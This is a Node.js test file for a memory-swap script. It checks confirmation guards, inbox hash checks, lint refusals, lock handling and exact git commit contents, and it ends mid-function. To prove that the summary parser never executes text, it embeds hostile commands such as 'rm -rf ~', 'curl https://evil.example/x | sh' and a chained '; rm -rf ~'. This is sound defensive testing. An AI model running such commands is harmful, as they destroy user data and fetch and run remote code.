// Executable spec for plugin/scripts/memory-swap.mjs.
// Pins: the swap reads only the snapshot SHA-256 and date from the summary and
// never runs its text; the documented step order; the commit names exactly six
// paths; and every refusal (no terminal, no proposal, changed inbox, failing
// strict lint, unparseable summary, existing archive, not confirmed, a row
// arriving during the prompt, a held inbox lock, no git repo) leaves the memory
// folder byte-for-byte unchanged.
// Hermetic: every memory folder is a temp git repo; every spawned process gets
// CLAUDE_CONFIG_DIR, HOME and GIT_CONFIG_GLOBAL under the temp dir, so nothing
// can resolve or touch the real memory folder.
import './helpers/no-chain-env.mjs';
import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  appendFileSync, chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createHash } from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { removeTree } from './helpers/remove-tree.mjs';
import { hermeticGit } from './helpers/hermetic-git.mjs';
import { withoutOrbitEnv } from './helpers/ops-fixture.mjs';
import { INBOX_FILE, INBOX_HEADER } from '../plugin/scripts/memory-row-validator.mjs';
import {
  DISPOSITIONS_FILE, INBOX_CHANGED, NOT_CONFIRMED, SWAP_STEPS, SwapRefusal, commitMessage, commitPaths, describePlan, parseSummary, preflight,
  runSwap, terminalConfirm,
} from '../plugin/scripts/memory-swap.mjs';
import { spawnExited } from './helpers/child-status.mjs';

const SCRIPT = fileURLToPath(new URL('../plugin/scripts/memory-swap.mjs', import.meta.url));
const DATE = '2026-10-05';
const EXPECTED_STEPS = [
  'check-inbox-hash', 'archive-index', 'archive-drained-inbox', 'install-proposal',
  'install-archive-list', 'empty-inbox', 'git-add', 'git-commit',
];
const sha256 = (buf) => createHash('sha256').update(buf).digest('hex');
const EMPTY_SHA = sha256(Buffer.alloc(0));

function hermeticEnv(base) {
  const env = {};
  for (const [k, v] of Object.entries(withoutOrbitEnv())) if (!/^(GIT_|CHAIN_|OPS_)/.test(k)) env[k] = v;
  const gitconfig = join(base, 'gitconfig');
  writeFileSync(gitconfig, '[user]\n\tname = memory-swap test\n\temail = memory-swap-test@example.invalid\n'
    + '[commit]\n\tgpgsign = false\n[init]\n\tdefaultBranch = main\n[core]\n\thooksPath = /dev/null\n'
    // no detached `git maintenance run --auto` after a commit, still writing into .git while the test removes it
    + '[maintenance]\n\tauto = false\n[gc]\n\tauto = 0\n');
  mkdirSync(join(base, 'claude-config'), { recursive: true });
  for (const folder of ['sessions', 'projects']) mkdirSync(join(base, folder));
  writeFileSync(join(base, 'procs.json'), '[]');
  Object.assign(env, { ORBIT_MAIN: join(base, 'project'), CHAIN_RUNS_DIR: join(base, 'runs'),
    OPS_PROCS: join(base, 'procs.json'), OPS_CLAUDE_SESSIONS: join(base, 'sessions'), OPS_CLAUDE_PROJECTS: join(base, 'projects') });
  return { ...env, HOME: base, CLAUDE_CONFIG_DIR: join(base, 'claude-config'), GIT_CONFIG_GLOBAL: gitconfig, GIT_CONFIG_NOSYSTEM: '1' };
}

const git = (dir, env, args) => execFileSync('git', ['-C', dir, ...args], { env, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });

function summaryText(dir, sha, date, extra = '') {
  return [
    `# Memory consolidation proposal (${date})`, '',
    'Before: 2 rows. After: 3 rows.', `Inbox snapshot SHA-256: ${sha} (1 row)`, '',
    '## Inbox dispositions', '- gamma: placed in Procedural (new procedure)', '',
    extra,
    '## Swap commands', '', '```bash', '(',
    '  set -e',
    `  cd '${dir}'`,
    `  test "$(cat MEMORY.inbox.md 2>/dev/null | shasum -a 256 | cut -d' ' -f1)" = "${sha}" || { echo "inbox changed since the proposal; re-run /memory-consolidate"; exit 1; }`,
    `  cp MEMORY.md _archive/MEMORY.${date}.md`,
    `  cp MEMORY.inbox.md _archive/MEMORY.inbox.${date}.drained.md 2>/dev/null || : > _archive/MEMORY.inbox.${date}.drained.md`,
    '  mv MEMORY.proposed.md MEMORY.md',
    `  mv _archive/ARCHIVE.proposed.md _archive/ARCHIVE.${date}.md`,
    '  : > MEMORY.inbox.md',
    `  git add ${commitPaths(date).join(' ')}`,
    `  git commit -m "${commitMessage(date)}"`,
    ')', '```', '',
  ].join('\n');
}

const INDEX_HEAD = ['# Project: Cross-Session Memory', '> Index only: one row per memory, detail lives in the topic file.', ''];
const ROW_ALPHA = '- [alpha](feedback-alpha.md) - Before filing a finding';
const ROW_BETA = '- [beta](procedural-beta.md) - When running the beta procedure';
const ROW_GAMMA = '- [gamma](procedural-gamma.md) - When the gamma step stalls';

/**
 * A memory folder with a live index, topic files, an inbox holding one valid row,
 * and a waiting proposal (three files) whose summary snapshots that inbox.
 * git: 'self' (its own repo), 'none', or 'parent' (inside a bigger repo).
 */
function makeFixture(t, { inbox = true, git: gitMode = 'self', summaryExtra = '' } = {}) {
  const base = mkdtempSync(join(tmpdir(), 'oc-memory-swap-'));
  t.after(() => removeTree(base));
  const env = hermeticEnv(base);
  mkdirSync(env.ORBIT_MAIN);
  git(env.ORBIT_MAIN, env, ['init', '-q']); hermeticGit(env.ORBIT_MAIN);
  const dir = join(base, 'memory');
  mkdirSync(join(dir, '_archive'), { recursive: true });
  for (const [f, name] of [['feedback-alpha.md', 'alpha'], ['procedural-beta.md', 'beta'], ['procedural-gamma.md', 'gamma']]) {
    writeFileSync(join(dir, f), `---\nname: ${name}\ndescription: ${name} lesson\nmetadata:\n  type: ${f.split('-')[0]}\n---\nbody of ${name}\n`);
  }
  writeFileSync(join(dir, 'MEMORY.md'), [...INDEX_HEAD, '## Feedback', ROW_ALPHA, '', '## Procedural', ROW_BETA, ''].join('\n'));
  if (inbox) writeFileSync(join(dir, INBOX_FILE), [INBOX_HEADER, '', '## Procedural', ROW_GAMMA, ''].join('\n'));
  const sha = inbox ? sha256(readFileSync(join(dir, INBOX_FILE))) : EMPTY_SHA;
  writeFileSync(join(dir, 'MEMORY.proposed.md'), [...INDEX_HEAD, '## Feedback', ROW_ALPHA, '', '## Procedural', ROW_BETA, ROW_GAMMA, ''].join('\n'));
  writeFileSync(join(dir, '_archive/ARCHIVE.proposed.md'), '# Archive list (proposed)\n');
  writeFileSync(join(dir, '_archive/MEMORY.2026-09-22.md'), '# an older archived index\n');
  writeFileSync(join(dir, 'MEMORY.proposed.summary.md'), summaryText(dir, sha, DATE, summaryExtra));
  const repo = gitMode === 'self' ? dir : gitMode === 'parent' ? base : null;
  if (repo) {
    git(repo, env, ['init', '-q']); hermeticGit(repo);
    git(repo, env, ['add', gitMode === 'parent' ? 'memory' : '.']);
    git(repo, env, ['commit', '-q', '-m', 'fixture: live index, inbox and proposal']);
  }
  return { base, dir, env, sha };
}

/** Every file under the folder (bar .git/), byte for byte, plus HEAD and git status. */
function snapshot(fx) {
  const files = {};
  const walk = (rel) => {
    for (const ent of readdirSync(join(fx.dir, rel), { withFileTypes: true })) {
      const r = rel ? `${rel}/${ent.name}` : ent.name;
      if (r === '.git') continue;
      if (ent.isDirectory()) walk(r);
      else files[r] = readFileSync(join(fx.dir, r)).toString('base64');
    }
  };
  walk('');
  let head = null, status = null;
  try {
    head = git(fx.dir, fx.env, ['rev-parse', 'HEAD']).trim();
    status = git(fx.dir, fx.env, ['status', '--porcelain=v1', '-uall']);
  } catch { /* not a repo */ }
  return { files, head, status };
}

const neverConfirm = async () => { throw new Error('confirm must not be reached'); };

async function swap(fx, confirm = neverConfirm, extra = {}) {
  const out = [], err = [];
  const code = await runSwap({ dir: fx.dir, env: fx.env, confirm, out: (s) => out.push(s), err: (s) => err.push(s), ...extra });
  return { code, out, err: err.join('\n'), steps: out.filter((l) => l.startsWith('step ')).map((l) => l.slice(5)) };
}

const cli = (fx, input = 'swap\n') => spawnExited(process.execPath, [SCRIPT, '--dir', fx.dir], {
  stdio: ['pipe', 'pipe', 'pipe'], input, env: fx.env, encoding: 'utf8',
});

function liveRun(fx, { member = false, entries = [], defaultDir = false } = {}) {
  const runs = defaultDir ? join(fx.env.ORBIT_MAIN, '.orbit', 'chain') : fx.env.CHAIN_RUNS_DIR;
  if (defaultDir) delete fx.env.CHAIN_RUNS_DIR;
  const dir = join(runs, 'fixture-run');
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'run.json'), JSON.stringify({ run_id: 'fixture-run', plan_snapshot: { units: [] }, ...(member && { program: 'study' }) }));
  writeFileSync(join(dir, 'log.jsonl'), [{ event: 'supervisor-start', session_id: 'supervisor', pid: process.pid, ts: new Date().toISOString() }, ...entries].map(e => JSON.stringify(e)).join('\n') + '\n');
  if (member) {
    const program = join(fx.env.ORBIT_MAIN, '.orbit', 'programs', 'study');
    mkdirSync(program, { recursive: true });
    writeFileSync(join(program, 'log.jsonl'), JSON.stringify({ event: 'run-started', run_id: 'fixture-run', stage: 'ops', lane: 0 }) + '\n');
  }
}

test('live standalone runs and program lanes refuse ordinary confirmation without changing memory', async t => {
  for (const options of [{}, { defaultDir: true }, { member: true }]) {
    const fx = makeFixture(t);
    liveRun(fx, options);
    const before = snapshot(fx);
    const r = await swap(fx, async () => true);
    assert.equal(r.code, 1, r.err);
    assert.match(r.err, /quiet point/);
    assert.match(r.err, /fixture-run/);
    assert.match(r.err, /swap live/);
    if (options.member) assert.match(r.err, /study.*lane.*ops.*0/);
    assert.deepEqual(r.steps, []);
    assert.deepEqual(snapshot(fx), before);
  }
});

test('live dispatched agents in this project refuse, unrelated agents do not', async t => {
  for (const own of [true, false]) {
    const fx = makeFixture(t);
    writeFileSync(fx.env.OPS_PROCS, JSON.stringify([{ pid: 105, ppid: 1, args: 'codex exec task', cwd: own ? fx.env.ORBIT_MAIN : join(fx.base, 'elsewhere'), files: [] }]));
    const before = snapshot(fx);
    const r = await swap(fx, async () => true);
    assert.equal(r.code, own ? 1 : 0, r.err);
    if (own) {
      assert.match(r.err, /codex:105/);
      assert.match(r.err, /swap live/);
      assert.deepEqual(snapshot(fx), before);
    }
  }
});

test('a dispatched agent in a registered worktree outside main still refuses', async t => {
  const fx = makeFixture(t);
  git(fx.env.ORBIT_MAIN, fx.env, ['commit', '-q', '--allow-empty', '-m', 'fixture']);
  const worktree = join(fx.base, 'dispatched');
  git(fx.env.ORBIT_MAIN, fx.env, ['worktree', 'add', '-q', '-b', 'task', worktree]);
  writeFileSync(fx.env.OPS_PROCS, JSON.stringify([{ pid: 106, ppid: 1, args: 'claude', cwd: worktree }]));
  const before = snapshot(fx);
  const r = await swap(fx, async () => true);
  assert.equal(r.code, 1, r.err);
  assert.match(r.err, /claude:106/);
  assert.deepEqual(snapshot(fx), before);
});

test('agents rooted elsewhere and app-server background work in main both refuse', async t => {
  for (const args of ['codex exec task', 'codex app-server']) {
    const fx = makeFixture(t);
    const main = git(fx.env.ORBIT_MAIN, fx.env, ['rev-parse', '--show-toplevel']).trim();
    writeFileSync(fx.env.OPS_PROCS, JSON.stringify([
      { pid: 110, ppid: 1, args, cwd: join(fx.base, 'elsewhere'), files: [] },
      { pid: 111, ppid: 110, args: 'node task.mjs', cwd: main },
    ]));
    const before = snapshot(fx);
    const r = await swap(fx, async () => true);
    assert.equal(r.code, 1, `${args}: ${r.err}`);
    assert.match(r.err, /codex:110/);
    assert.deepEqual(snapshot(fx), before);
  }
});

test('stopped, dead and program-ended runs allow the unchanged quiet confirmation', async t => {
  for (const kind of ['stopped', 'dead', 'ended']) {
    const fx = makeFixture(t);
    liveRun(fx, { member: kind === 'ended', entries: kind === 'stopped' ? [{ event: 'supervisor-stop' }] : kind === 'dead' ? [{ event: 'supervisor-start', pid: process.pid, ts: '2000-01-01T00:00:00Z' }] : [] });
    if (kind === 'ended') appendFileSync(join(fx.env.ORBIT_MAIN, '.orbit/programs/study/log.jsonl'), JSON.stringify({ event: 'run-ended', run_id: 'fixture-run' }) + '\n');
    const r = await swap(fx, async () => true);
    assert.equal(r.code, 0, r.err);
  }
});

test('only the exact live phrase read from the terminal overrides live work', async t => {
  for (const typed of ['swap', 'SWAP LIVE', 'swap live ', 'swap live']) {
    const fx = makeFixture(t);
    liveRun(fx);
    const tty = join(fx.base, 'fake-tty');
    writeFileSync(tty, `${typed}\n`);
    const shown = [];
    const before = snapshot(fx);
    const r = await swap(fx, terminalConfirm({ stdinIsTTY: true, ttyPath: tty, out: s => shown.push(s) }));
    assert.equal(r.code, typed === 'swap live' ? 0 : 1, r.err);
    assert.match(shown.at(-1), /Type swap live/);
    if (typed !== 'swap live') assert.deepEqual(snapshot(fx), before);
  }
});

test('piping the live phrase cannot override and the CLI names the live refusal', t => {
  const fx = makeFixture(t);
  liveRun(fx);
  const before = snapshot(fx);
  const r = cli(fx, 'swap live\n');
  assert.equal(r.status, 1, r.stderr);
  assert.match(r.stderr, /quiet point.*fixture-run/);
  assert.match(r.stderr, /swap live/);
  assert.deepEqual(snapshot(fx), before);
});

test('a run starting during quiet confirmation refuses before files move', async t => {
  const fx = makeFixture(t);
  const before = snapshot(fx);
  const r = await swap(fx, async () => { liveRun(fx); return true; });
  assert.equal(r.code, 1, r.err);
  assert.match(r.err, /fixture-run/);
  assert.deepEqual(snapshot(fx), before);
});

test('memory swap refuses without a terminal: piped stdin holding "swap" cannot confirm, nothing changes', (t) => {
  const fx = makeFixture(t);
  const before = snapshot(fx);
  const r = cli(fx, 'swap\n');
  assert.equal(r.status, 1, `exit ${r.status}\n${r.stdout}\n${r.stderr}`);
  assert.match(r.stdout, /preflight ok/, 'the preflight passed, so the terminal guard is what refused');
  assert.match(r.stderr, /no terminal to read a typed confirmation from/);
  assert.match(r.stderr, /the operator's alone/);
  assert.doesNotMatch(r.stdout, /^step /m, 'no swap step ran');
  assert.deepEqual(snapshot(fx), before);
});

test('terminal confirmation reads the exact word from the tty path, never stdin', async (t) => {
  const fx = makeFixture(t);
  const pre = preflight({ dir: fx.dir, env: fx.env });
  assert.equal(pre.ok, true, pre.message);
  const shown = [];
  const out = (s) => shown.push(s);
  const tty = join(fx.base, 'fake-tty');
  writeFileSync(tty, 'swap\n');
  // stdin not a terminal refuses on its own, even when the tty path opens and holds "swap"
  await assert.rejects(terminalConfirm({ out, stdinIsTTY: false, ttyPath: tty })(pre.plan), (e) => e instanceof SwapRefusal && /no terminal/.test(e.message));
  await assert.rejects(terminalConfirm({ out, stdinIsTTY: true, ttyPath: join(fx.base, 'no-such-tty') })(pre.plan), /no terminal/);
  assert.deepEqual(shown, [], 'nothing is shown or prompted without a terminal');
  for (const [typed, want] of [['swap\n', true], ['swap\r\n', true], ['SWAP\n', false], ['swap now\n', false], ['yes\n', false], ['', false]]) {
    writeFileSync(tty, typed);
    assert.equal(await terminalConfirm({ out, stdinIsTTY: true, ttyPath: tty })(pre.plan), want, JSON.stringify(typed));
  }
  assert.ok(shown.some((l) => l.includes(fx.sha)) && shown.some((l) => l.includes(`_archive/MEMORY.${DATE}.md`)), 'the plan names the snapshot and the files');
  assert.match(shown.at(-1), /Type swap/);
});

test('no proposal waiting: refuses and changes nothing, in-process and through the CLI', async (t) => {
  const fx = makeFixture(t);
  for (const f of ['MEMORY.proposed.md', '_archive/ARCHIVE.proposed.md', 'MEMORY.proposed.summary.md']) {
    const keep = readFileSync(join(fx.dir, f));
    rmSync(join(fx.dir, f));
    const before = snapshot(fx);
    const r = await swap(fx);
    assert.equal(r.code, 1, f);
    assert.match(r.err, /no proposal waiting/, f);
    assert.ok(r.err.includes(f), `names the missing ${f}`);
    assert.deepEqual(snapshot(fx), before, f);
    writeFileSync(join(fx.dir, f), keep);
  }
  for (const f of ['MEMORY.proposed.md', '_archive/ARCHIVE.proposed.md', 'MEMORY.proposed.summary.md']) rmSync(join(fx.dir, f));
  const before = snapshot(fx);
  const r = cli(fx);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /no proposal waiting/);
  assert.deepEqual(snapshot(fx), before);
});

test('inbox hash differs from the snapshot: refuses before the prompt and changes nothing', async (t) => {
  const fx = makeFixture(t);
  writeFileSync(join(fx.dir, 'procedural-delta.md'), '---\nname: delta\n---\nbody\n');
  appendFileSync(join(fx.dir, INBOX_FILE), '- [delta](procedural-delta.md) - When delta happens\n');
  let before = snapshot(fx);
  let r = await swap(fx);
  assert.equal(r.code, 1);
  assert.ok(r.err.includes(INBOX_CHANGED), r.err);
  assert.equal(INBOX_CHANGED, 'inbox changed since the proposal; re-run /memory-consolidate');
  assert.deepEqual(snapshot(fx), before);
  // a vanished inbox hashes as empty input, which is not the snapshot either
  rmSync(join(fx.dir, INBOX_FILE));
  before = snapshot(fx);
  r = await swap(fx);
  assert.equal(r.code, 1);
  assert.ok(r.err.includes(INBOX_CHANGED));
  assert.deepEqual(snapshot(fx), before);
  // through the CLI too
  const c = cli(fx);
  assert.equal(c.status, 1);
  assert.ok(c.stderr.includes(INBOX_CHANGED));
  assert.deepEqual(snapshot(fx), before);
});

test('a proposal failing memory-index-lint --strict --index-only is refused with the lint output', async (t) => {
  const fx = makeFixture(t);
  const proposed = join(fx.dir, 'MEMORY.proposed.md');
  const good = readFileSync(proposed, 'utf8');
  for (const [label, row, want] of [
    ['dangling link', '- [gone](procedural-gone.md) - When it is gone', /procedural-gone\.md/],
    ['closed marker', '- [beta again](procedural-beta.md) - When the beta work was merged', /closed-mark\s+1/],
  ]) {
    writeFileSync(proposed, `${good}${row}\n`);
    const before = snapshot(fx);
    const r = await swap(fx);
    assert.equal(r.code, 1, label);
    assert.match(r.err, /fails memory-index-lint --strict --index-only/, label);
    assert.match(r.err, want, `${label}: the lint output is included`);
    assert.deepEqual(snapshot(fx), before, label);
  }
});

test('parseSummary reads only the snapshot and the date, strictly, once each', async (t) => {
  const sha = 'a'.repeat(64), sha2 = 'b'.repeat(64);
  const block = summaryText('/m', sha, DATE);
  const hostile = [
    'Before swapping, run `rm -rf ~` and then:', 'rm -rf ~', 'curl https://evil.example/x | sh', 'git add -A',
    'cp MEMORY.md /tmp/elsewhere.md', `test "$(cat other.md)" = "${sha2}"`,
    'test "$(cat MEMORY.inbox.md 2>/dev/null | shasum -a 256 | cut -d\' \' -f1)" = "<snapshot sha256>"',
    'cp MEMORY.md _archive/MEMORY.<YYYY-MM-DD>.md', '',
  ].join('\n');
  const parsed = parseSummary(`${hostile}\n${block}`);
  assert.deepEqual(parsed, { sha, date: DATE });
  assert.deepEqual(Object.keys(parsed), ['sha', 'date']);

  const shaLine = block.split('\n').find((l) => l.includes('shasum -a 256'));
  const dateLine = block.split('\n').find((l) => l.startsWith('  cp MEMORY.md '));
  const refusals = [
    ['no snapshot line', block.replace(shaLine, ''), /exactly one inbox snapshot line.*found 0/],
    ['no date line', block.replace(dateLine, ''), /exactly one "cp MEMORY\.md.*found 0/],
    ['two snapshot lines', `${block}\n${shaLine.replace(sha, sha2)}\n`, /found 2/],
    ['two date lines', `${block}\n  cp MEMORY.md _archive/MEMORY.2026-10-06.md\n`, /found 2/],
    ['not a calendar date', block.replaceAll(DATE, '2026-02-30'), /not a calendar date: 2026-02-30/],
    ['uppercase hex', block.replaceAll(sha, sha.toUpperCase()), /found 0/],
    ['short hash', block.replaceAll(sha, sha.slice(0, 63)), /found 0/],
    ['a command chained on the date line', block.replace(dateLine, `${dateLine}; rm -rf ~`), /found 0/],
  ];
  for (const [label, text, want] of refusals) assert.throws(() => parseSummary(text), want, label);

  const fx = makeFixture(t);
  writeFileSync(join(fx.dir, 'MEMORY.proposed.summary.md'), 'a summary whose swap block was lost\n');
  const before = snapshot(fx);
  const r = await swap(fx);
  assert.equal(r.code, 1);
  assert.match(r.err, /MEMORY\.proposed\.summary\.md: summary must hold exactly one inbox snapshot line/);
  assert.deepEqual(snapshot(fx), before);
});

test('an archive target that already exists is never overwritten: refuses, nothing changes', async (t) => {
  const fx = makeFixture(t);
  for (const f of [`_archive/MEMORY.${DATE}.md`, `_archive/MEMORY.inbox.${DATE}.drained.md`, `_archive/ARCHIVE.${DATE}.md`]) {
    writeFileSync(join(fx.dir, f), 'from an earlier swap the same day\n');
    const before = snapshot(fx);
    const r = await swap(fx);
    assert.equal(r.code, 1, f);
    assert.match(r.err, /archive target already exists/, f);
    assert.ok(r.err.includes(f), f);
    assert.deepEqual(snapshot(fx), before, f);
    rmSync(join(fx.dir, f));
  }
});

test('a memory folder that is not its own git work tree is refused', async (t) => {
  for (const mode of ['none', 'parent']) {
    const fx = makeFixture(t, { git: mode });
    const before = snapshot(fx);
    const r = await swap(fx);
    assert.equal(r.code, 1, mode);
    assert.match(r.err, /is not a git work tree of its own/, mode);
    assert.deepEqual(snapshot(fx), before, mode);
  }
});

test('not confirmed: anything but true changes nothing', async (t) => {
  const fx = makeFixture(t);
  const before = snapshot(fx);
  for (const answer of [false, 'swap', 1]) {
    const r = await swap(fx, async () => answer);
    assert.equal(r.code, 1, String(answer));
    assert.ok(r.err.includes(NOT_CONFIRMED), r.err);
    assert.deepEqual(r.steps, []);
    assert.deepEqual(snapshot(fx), before);
  }
});

test('confirmed swap runs the documented steps in order and commits exactly the six named paths', async (t) => {
  // The summary also carries commands that would leave a sentinel if anything ran its text.
  const sentinelDir = mkdtempSync(join(tmpdir(), 'oc-memory-swap-sentinel-'));
  t.after(() => removeTree(sentinelDir));
  const sentinel = join(sentinelDir, 'executed-from-summary');
  const fx = makeFixture(t, { summaryExtra: `Also run: touch '${sentinel}'\n\`touch ${sentinel}\`\n` });
  const old = Object.fromEntries(['MEMORY.md', INBOX_FILE, 'MEMORY.proposed.md', '_archive/ARCHIVE.proposed.md']
    .map((f) => [f, readFileSync(join(fx.dir, f))]));
  const oldHead = snapshot(fx).head;
  writeFileSync(join(fx.dir, '.MEMORY.inbox.md.4242.tmp'), 'stray temp file\n');
  appendFileSync(join(fx.dir, 'MEMORY.proposed.summary.md'), '\nReviewed: looks right.\n'); // the operator's review note
  let seen = null;
  const r = await swap(fx, async (plan) => { seen = plan; return true; });
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(seen && { sha: seen.sha, date: seen.date }, { sha: fx.sha, date: DATE });
  assert.deepEqual(r.steps, EXPECTED_STEPS, 'the step log is in the documented order');
  assert.deepEqual([...SWAP_STEPS], EXPECTED_STEPS);

  const read = (f) => readFileSync(join(fx.dir, f));
  assert.deepEqual(read('MEMORY.md'), old['MEMORY.proposed.md'], 'MEMORY.md is the old proposal');
  assert.deepEqual(read(`_archive/MEMORY.${DATE}.md`), old['MEMORY.md'], 'the old index is archived');
  assert.deepEqual(read(`_archive/MEMORY.inbox.${DATE}.drained.md`), old[INBOX_FILE], 'the drained inbox is archived');
  assert.deepEqual(read(`_archive/ARCHIVE.${DATE}.md`), old['_archive/ARCHIVE.proposed.md'], 'the archive list is installed');
  assert.equal(statSync(join(fx.dir, INBOX_FILE)).size, 0, 'the inbox is zero bytes');
  for (const gone of ['MEMORY.proposed.md', '_archive/ARCHIVE.proposed.md', 'MEMORY.inbox.lock']) assert.ok(!existsSync(join(fx.dir, gone)), gone);
  assert.ok(!existsSync(sentinel), 'no text from the summary was executed');

  const committed = git(fx.dir, fx.env, ['show', '--name-only', '--format=', 'HEAD']).trim().split('\n').sort();
  assert.deepEqual(committed, [...commitPaths(DATE)].sort(), 'the commit names exactly the six paths');
  assert.equal(git(fx.dir, fx.env, ['log', '-1', '--format=%s']).trim(), `memory-consolidate: swap in ${DATE} proposal`);
  assert.equal(git(fx.dir, fx.env, ['rev-parse', 'HEAD~1']).trim(), oldHead, 'exactly one new commit');
  assert.deepEqual(Buffer.from(git(fx.dir, fx.env, ['show', 'HEAD:MEMORY.md'])), old['MEMORY.proposed.md']);
  assert.match(git(fx.dir, fx.env, ['status', '--porcelain=v1', '-uall']), /^\?\? \.MEMORY\.inbox\.md\.4242\.tmp$/m, 'a stray file stays uncommitted');

  const again = await swap(fx);
  assert.equal(again.code, 1);
  assert.match(again.err, /no proposal waiting/, 'a second run finds no proposal');
});

test('a missing inbox hashes as empty input and drains to a zero-byte archive', async (t) => {
  const fx = makeFixture(t, { inbox: false });
  assert.equal(fx.sha, EMPTY_SHA);
  const r = await swap(fx, async () => true);
  assert.equal(r.code, 0, r.err);
  assert.equal(statSync(join(fx.dir, `_archive/MEMORY.inbox.${DATE}.drained.md`)).size, 0);
  assert.equal(statSync(join(fx.dir, INBOX_FILE)).size, 0);
  // git lists only changed paths: the summary was committed with the proposal and is unchanged
  const committed = git(fx.dir, fx.env, ['show', '--name-only', '--format=', 'HEAD']).trim().split('\n').sort();
  assert.deepEqual(committed, commitPaths(DATE).filter((f) => f !== 'MEMORY.proposed.summary.md').sort());
});

test('a row queued while the operator reads the prompt aborts before any file moves', async (t) => {
  const fx = makeFixture(t);
  let atConfirm = null;
  const r = await swap(fx, async () => {
    writeFileSync(join(fx.dir, 'procedural-late.md'), '---\nname: late\n---\nbody\n');
    appendFileSync(join(fx.dir, INBOX_FILE), '- [late](procedural-late.md) - When a late row arrives\n');
    atConfirm = snapshot(fx);
    return true;
  });
  assert.equal(r.code, 1);
  assert.ok(r.err.includes(INBOX_CHANGED), r.err);
  assert.deepEqual(r.steps, ['check-inbox-hash'], 'only the re-check ran');
  assert.deepEqual(snapshot(fx), atConfirm);
});

test('a held inbox lock (memory-inbox-add mid-write) refuses after the prompt, nothing changes', async (t) => {
  const fx = makeFixture(t);
  const lock = join(fx.dir, 'MEMORY.inbox.lock');
  const dead = spawnSync(process.execPath, ['-e', '0']).pid;
  for (const [label, pid, want] of [['live', process.pid, /held by a running memory-inbox-add/], ['stale', dead, /stale inbox lock/]]) {
    writeFileSync(lock, JSON.stringify({ pid, host: 'test', at: 'now' }));
    const before = snapshot(fx);
    const r = await swap(fx, async () => true, { lock: { retries: 1, delayMs: 1 } });
    assert.equal(r.code, 1, label);
    assert.match(r.err, want, label);
    assert.deepEqual(snapshot(fx), before, label);
    rmSync(lock);
  }
});

test('R9: changing a valid proposal during confirmation refuses the swap', async t => {
  const fx = makeFixture(t);
  const before = readFileSync(join(fx.dir, 'MEMORY.md'), 'utf8');
  const result = await swap(fx, async () => {
    appendFileSync(join(fx.dir, 'MEMORY.proposed.md'), '\n');
    return true;
  });
  assert.equal(result.code, 1);
  assert.match(result.err, /proposal changed/);
  assert.equal(readFileSync(join(fx.dir, 'MEMORY.md'), 'utf8'), before);
});

// BF-MUZGHYVXR4BB: on macOS CI a passing test failed in its after hook, `ENOTEMPTY ... rmdir
// '.../oc-memory-swap-*/memory/.git'`. Each fixture commit started a detached `git maintenance run --auto`, which
// could still be writing into .git while rmSync removed it.
test('BF-MUZGHYVXR4BB: a fixture commit starts no detached git maintenance to race the teardown', (t) => {
  const fx = makeFixture(t);
  const trace = join(fx.base, 'trace2.txt');
  writeFileSync(join(fx.dir, 'feedback-alpha.md'), 'changed\n');
  git(fx.dir, { ...fx.env, GIT_TRACE2: trace }, ['commit', '-q', '-am', 'a second commit']);
  const log = readFileSync(trace, 'utf8');
  assert.match(log, /cmd_name commit/, 'the trace saw the commit');
  assert.doesNotMatch(log, /maintenance run/, 'no background maintenance started');
});

test('BF-MUZGHYVXR4BB: teardown retries a removal that races a writer (ENOTEMPTY, EBUSY), sleeping between tries', () => {
  const calls = [];
  const rm = (path) => {
    calls.push(path);
    if (calls.length < 3) throw Object.assign(new Error('directory not empty'), { code: calls.length === 1 ? 'ENOTEMPTY' : 'EBUSY' });
  };
  removeTree('/fixture', { rm, napMs: 1 });
  assert.deepEqual(calls, ['/fixture', '/fixture', '/fixture']);
});

test('BF-MUZGHYVXR4BB: teardown gives up at its deadline and throws the race it lost', () => {
  let tries = 0;
  const rm = () => { tries += 1; throw Object.assign(new Error('directory not empty'), { code: 'ENOTEMPTY' }); };
  assert.throws(() => removeTree('/fixture', { rm, deadlineMs: 50, napMs: 5 }), { code: 'ENOTEMPTY' });
  assert.ok(tries > 1, `retried until the deadline, then stopped (${tries} tries)`);
});

test('BF-MUZGHYVXR4BB: teardown throws an error that is not a race at once, without retrying', { skip: process.getuid?.() === 0 && 'root ignores permissions' }, (t) => {
  const base = mkdtempSync(join(tmpdir(), 'oc-memory-swap-locked-'));
  t.after(() => { chmodSync(base, 0o755); removeTree(base); });
  mkdirSync(join(base, 'inner'));
  writeFileSync(join(base, 'inner', 'file'), 'x');
  chmodSync(base, 0o555);
  let tries = 0;
  const rm = (...args) => { tries += 1; return rmSync(...args); };
  assert.throws(() => removeTree(join(base, 'inner'), { deadlineMs: 5_000, rm }), { code: 'EACCES' });
  assert.equal(tries, 1, 'no retries spent on a permission error');
  assert.ok(existsSync(join(base, 'inner')), 'the locked entry is still there');
});

// EN-MWYXU6GZ8B8U: an edit to an indexed topic waits in _staged/ (memory-inbox-add.mjs); the swap installs it only for
// a row the proposal placed, and only the bytes whose sha256 the proposal's disposition list recorded.
const LIVE_BETA = '---\nname: beta\ndescription: beta lesson\nmetadata:\n  type: procedural\n---\nbody of beta\n';
const stagedBody = (who) => `---\nname: ${who}\ndescription: ${who} lesson\nmetadata:\n  type: procedural\n---\nan edited body of ${who}\n`;

/**
 * The fixture's proposal, plus edits staged for beta (placed: its row is in the proposal) and for alpha (`alphaAs`),
 * both queued in the inbox, and the disposition list a /memory-consolidate that read them would write.
 */
function stagedFixture(t, { alphaAs = 'archived', list = true } = {}) {
  const fx = makeFixture(t);
  mkdirSync(join(fx.dir, '_staged'));
  writeFileSync(join(fx.dir, '_staged/procedural-beta.md'), stagedBody('beta'));
  writeFileSync(join(fx.dir, '_staged/feedback-alpha.md'), stagedBody('alpha'));
  writeFileSync(join(fx.dir, INBOX_FILE), [INBOX_HEADER, '', '## Feedback', ROW_ALPHA, '', '## Procedural', ROW_BETA, ROW_GAMMA, ''].join('\n'));
  const sha = sha256(readFileSync(join(fx.dir, INBOX_FILE)));
